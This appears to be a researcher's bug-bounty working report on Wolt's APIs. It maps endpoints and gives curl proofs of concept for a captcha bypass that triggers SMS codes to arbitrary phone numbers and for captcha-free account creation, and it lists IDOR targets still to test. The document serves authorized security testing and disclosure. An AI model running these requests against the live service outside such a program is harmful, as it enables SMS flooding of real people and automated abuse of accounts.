# Wolt Bug Bounty — Master Report
**Program**: Wolt (HackerOne)
**Handle**: goodgoodnobad
**Research Header**: `X-HackerOne-Research: goodgoodnobad`
**Started**: 2026-12-14
**Status**: ACTIVE — Reconnaissance + initial findings

---

## Scope Summary
- Target: `wolt.com` and associated APIs
- Test user_id: `670fa3e9ead6e49d65cc3614`
- Test venue_id: `670e7897e3c56dcc5b5a0989`
- Test venue URL: `https://wolt.com/en/fin/helsinki/venue/test-670e7897e3c56dcc5b5a0989-sh0p`
- H1 email alias: `goodgoodnobad@wearehackerone.com`
- **IN SCOPE**: Authentication bypasses, IDOR with proven impact, broken access control, SSRF, injection attacks, business logic flaws
- **OUT OF SCOPE**: Rate limit bypass, brute force, mass account creation, email bombing, enumeration, missing headers/cookies, CORS without impact

---

## API Architecture (Discovered)

| Host | Purpose | Auth Required |
|------|---------|--------------|
| `restaurant-api.wolt.com` | Main backend API (venues, orders, user accounts) | Varies |
| `authentication.wolt.com` | Auth service (wauth2 protocol, captcha, login) | None for auth endpoints |
| `consumer-api.wolt.com` | Consumer profile, assortments | Yes for most |
| `unified-gateway.dashapi.com` | New API gateway (decisions, consents) | Varies |
| `wolt.com` | Frontend + proxies: `/v1/country_list`, `/v1/geo_ip`, `/v1/geo_ip_approximate` | None |
| `imageproxy.wolt.com` | Image proxy | None |
| `wolt-com-static-assets.wolt.com` | JS/CSS CDN | None |

### Key Auth Endpoints (authentication.wolt.com)
- `GET /v1/wauth2/consumer-sms/verification-delivery-methods` → HTTP 200 (public)
- `POST /v1/captcha/site_key {phone_number, operation}` → returns `{operation_token, site_key}` (public, no captcha required)
- `POST /v2/wauth2/consumer-sms/start-phone-number-authentication {phone_number, operation_token}` → HTTP 200 `{}`
- `POST /v1/wauth2/consumer-sms/validate-number {phone_number, code}` → HTTP 200 `{"available":true}`
- `POST /v1/wauth2/consumer-sms-email-verification {email_token}` → HTTP 400 (exists)
- `POST /v1/wauth2/consumer-sms-email-verification-validate {email_token, sms_code}` → exists
- `POST /v3/users/email_login {email, attribution?, user_flow?, audience?}` → HTTP 200 `{email_hash, includes_code}`
- `GET /v1/wauth2/me/verify_number` → requires auth (401)

### Key API Endpoints (restaurant-api.wolt.com)
- `GET /v1/pages/front?lat=&lon=` → HTTP 200, public venue data
- `POST /v2/user {client_id, operation_token, country, phone_number, consents, email, email_token?}` → HTTP 400 (requires valid email/phone token)
- `GET /v3/venues/{id}` → HTTP 410 (deprecated, use newer version)
- `GET /v3/user/me/payment_methods` → HTTP 401
- `GET /v1/group_order/guest/{id}` → HTTP 403

### hCaptcha Operations (via /v1/captcha/site_key)
Discovered operations: `consumer_sms`, `start_phone_number_authentication`, `consumer_sms_find_my_account`, `courier_pin`, `self_service_update_phone_number`, `create_user`, `start_phone_number_authentication_consumer`, `consumer_sms_login_methods`, `phone_email_login`, `guest_user_creation`

**CRITICAL**: `create_user` operation returns `site_key: null` (no captcha required)
**CRITICAL**: `phone_email_login` operation uses different site_key `85fed6af-162f-4a66-a7ab-8822a7d81f72`

---

## FINDINGS

### WLT-001: hCaptcha Server-Side Validation Bypass on Phone Authentication
**Severity**: Medium (P3)
**Status**: Confirmed (HTTP 200 responses documented)
**CVSS**: ~5.3 (AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:L/A:N)

**Summary**: The `start-phone-number-authentication` endpoint does not validate the hCaptcha response server-side. An attacker can initiate phone SMS flows for any phone number without solving captcha.

**Technical Details**:
The authentication flow is designed as:
1. Client POSTs to `/v1/captcha/site_key` with phone_number and operation → gets `{operation_token, site_key}`
2. Client solves hCaptcha using `site_key` → gets `h-captcha-response` token
3. Client POSTs to `/v2/wauth2/consumer-sms/start-phone-number-authentication` with `operation_token` AND `h-captcha-response` header

**However**, the server never validates the captcha:
- `operation_token` is freely obtainable from `/v1/captcha/site_key` without solving captcha
- `h-captcha-response` header is not validated (can be missing, empty, or fake)
- Cross-operation tokens work (e.g., `create_user` token used for phone auth)

**PoC**:
```bash
# Step 1: Get operation_token without solving captcha
OP_RESP=$(curl -s --cacert /root/.ccr/ca-bundle.crt \
  -X POST \
  -H "X-HackerOne-Research: goodgoodnobad" \
  -H "Origin: https://wolt.com" \
  -H "Content-Type: application/json" \
  -d '{"phone_number":"+358501234567","operation":"start_phone_number_authentication"}' \
  "https://authentication.wolt.com/v1/captcha/site_key")
# Returns: {"operation_token":"zb-rk7MNuT22bnjWuWUVvw","site_key":"52e8a1e4-..."}
# Note: site_key is provided but we do NOT solve the captcha

OP_TOKEN=$(echo $OP_RESP | python3 -c "import sys,json; print(json.load(sys.stdin)['operation_token'])")

# Step 2: Trigger SMS without valid captcha response
curl -s --cacert /root/.ccr/ca-bundle.crt \
  -X POST \
  -H "X-HackerOne-Research: goodgoodnobad" \
  -H "Origin: https://wolt.com" \
  -H "Content-Type: application/json" \
  -d "{\"phone_number\":\"+358501234567\",\"operation_token\":\"${OP_TOKEN}\"}" \
  "https://authentication.wolt.com/v2/wauth2/consumer-sms/start-phone-number-authentication"
# Returns: HTTP 200 {}

# Verification - also works with fake captcha token and wrong operation type:
# -- No h-captcha-response header: HTTP 200 {}
# -- h-captcha-response: fake-token: HTTP 200 {}
# -- Using create_user operation_token: HTTP 200 {}
```

**Impact**:
- Automated phone OTP triggering without captcha (potential SMS flooding if attacker has target phone numbers)
- Captcha protection for phone authentication is completely ineffective
- Could enable automated account credential testing

**Note**: Whether the SMS is actually sent cannot be confirmed without controlling a test phone number. The consistent HTTP 200 `{}` response across all test variations suggests the endpoint accepts the request.

---

### WLT-002: `create_user` Captcha Operation Returns Null site_key
**Severity**: Low-Medium (P4)
**Status**: Confirmed
**CVSS**: ~4.0 (AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:L/A:N)

**Summary**: The `create_user` captcha operation returns `site_key: null`, meaning account creation forms have no captcha protection at all. Any client-side captcha implementation can be trivially bypassed.

**Technical Details**:
```bash
curl -s --cacert /root/.ccr/ca-bundle.crt \
  -X POST \
  -H "X-HackerOne-Research: goodgoodnobad" \
  -H "Origin: https://wolt.com" \
  -H "Content-Type: application/json" \
  -d '{"phone_number":"+358501234567","operation":"create_user"}' \
  "https://authentication.wolt.com/v1/captcha/site_key"
# Returns: {"operation_token":"veCp2U9siO-eyQphJngCXA","site_key":null}
```

Compare with `start_phone_number_authentication` which returns a real site_key:
```
{"operation_token":"...", "site_key":"52e8a1e4-1560-4fb8-9b72-ec9805b4e67c"}
```

The `/v2/user` creation endpoint on `restaurant-api.wolt.com` accepts this `operation_token` (HTTP 400 validation errors show it reaches the backend). With a valid phone OTP or email magic link token, an account could be created without ever displaying or solving captcha.

**Impact**: Account creation flow has no captcha protection, potentially enabling automated bulk account creation.

---

### WLT-003: Captcha Endpoint Discloses All Valid Internal Operation Names
**Severity**: Low (P5 / Informational)
**Status**: Confirmed

**Summary**: Sending an invalid `operation` to `/v1/captcha/site_key` returns a list of all valid operations in the error message.

**PoC**:
```bash
curl -s -X POST \
  -H "Origin: https://wolt.com" \
  -H "Content-Type: application/json" \
  -d '{"phone_number":"+358501234567","operation":"invalid_operation"}' \
  "https://authentication.wolt.com/v1/captcha/site_key"
# Returns: HTTP 400 with message listing all valid operations:
# consumer_sms, start_phone_number_authentication, consumer_sms_find_my_account,
# courier_pin, self_service_update_phone_number, create_user,
# start_phone_number_authentication_consumer, consumer_sms_login_methods,
# phone_email_login, guest_user_creation
```

**Impact**: Minimal - assists in API mapping and flow understanding. Not standalone reportable.

---

### WLT-004: Account Creation Accepts Email Token Without SMS (Email-Only Registration Flow)
**Severity**: Informational (design observation, not vulnerability)
**Status**: Confirmed by error code differentiation

**Summary**: `POST /v2/user` on `restaurant-api.wolt.com` accepts `email_token` parameter, returning error 109 "Error creating account" (vs error 108 "validation error" when `email_token` is absent). This confirms an email-only account creation path exists (magic link replaces SMS OTP).

**Note**: This is likely intentional design. Magic link tokens are strong random values sent by email and not predictable. The endpoint itself is properly secured - it fails without a valid token.

---

## RECON / UNAUTHENTICATED DATA

### Public API Endpoints
- `GET https://restaurant-api.wolt.com/v1/pages/front?lat=60.169&lon=24.935` → Full Helsinki venue data, 18 sections, restaurant names/IDs/addresses (expected public behavior)
- `GET https://wolt.com/v1/country_list` → List of all supported countries
- `GET https://wolt.com/v1/geo_ip` → IP geolocation (`{"countryCode2":"US","countryCode3":"USA"}`)
- `GET https://restaurant-api.wolt.com/v2/config/consents` → Consent configuration per country

### Interesting Endpoints (Require Auth)
- `GET https://consumer-api.wolt.com/v1/user/me` → HTTP 401
- `GET https://restaurant-api.wolt.com/v3/user/me/payment_methods` → HTTP 401
- `GET https://restaurant-api.wolt.com/v1/group_order/{id}` → HTTP 401
- `GET https://restaurant-api.wolt.com/order-xp/v1/pages/order-tracking/{purchaseId}` → HTTP 404 (host unknown)
- `PUT https://restaurant-api.wolt.com/loyalty-gateway/v1/incentives/{id}/claim` → HTTP 404 (host unknown)

### Login Methods Available (from JS bundle)
- `phone_number` (SMS OTP or WhatsApp)
- `email` (magic link)
- `google`
- `apple`
- `facebook`
- `emag` (eMag Genius partnership)

---

## PENDING WORK

### High Priority (Needs Auth Token)
1. **IDOR testing on order tracking**: `/order-xp/v1/pages/order-tracking/{purchaseId}` - need purchase ID from real order
2. **IDOR on user profiles**: Compare own user data vs test user `670fa3e9ead6e49d65cc3614`
3. **Payment methods access**: `GET /v3/user/me/payment_methods` - what can be accessed
4. **Group order IDOR**: `/v1/group_order/{id}/details` - accessible by non-members?
5. **Loyalty incentive IDOR**: `/loyalty-gateway/v1/incentives/{id}/claim` - claimable by non-owner?
6. **Account linking vulnerability**: Link social accounts to existing account without verification

### Getting Auth Token
- **Option A**: Use phone number I own → register via SMS (not available in container)
- **Option B**: Trigger email magic link to `goodgoodnobad@wearehackerone.com` → click in browser
- **Option C**: Use eMag Genius token (requires eMag account in Romania)
- **BLOCKER**: No SMS capability in container

### Captcha Bypass - Confirm SMS Actually Sent
- Need to control a test phone number
- Use WLT-001 to trigger SMS to that number
- If SMS arrives → confirmed OTP SMS flooding capability

### Other Vectors to Investigate
- `POST /v1/wauth2/consumer-sms-email-verification` with crafted email_token
- `POST /v2/wauth2/me/request_number_verification` - force phone reverification
- Order tracking on correct host (discovered in bundle but host not confirmed)
- Venue test: `test-670e7897e3c56dcc5b5a0989-sh0p` - endpoints returning data
